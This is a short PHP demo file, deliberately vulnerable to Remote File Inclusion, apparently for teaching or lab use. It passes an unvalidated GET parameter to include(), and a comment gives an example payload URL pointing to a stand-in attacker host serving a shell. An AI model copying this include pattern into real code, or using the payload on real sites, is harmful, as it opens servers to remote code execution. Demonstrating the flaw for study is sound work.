<?php
/**
 * VULNERABLE: Remote File Inclusion (RFI) Demo
 *
 * This script is intentionally vulnerable to demonstrate RFI.
 * It includes a file based on user input without validation.
 *
 * Prerequisites for RFI to work:
 * - allow_url_include = On (in php.ini)
 * - allow_url_fopen = On (default)
 *
 * Do NOT use this code in production.
 */

$page = $_GET['page'] ?? 'home.php';

// VULNERABLE: No validation - attacker can pass a remote URL
// e.g. ?page=http://evil.com/shell.txt
include($page);
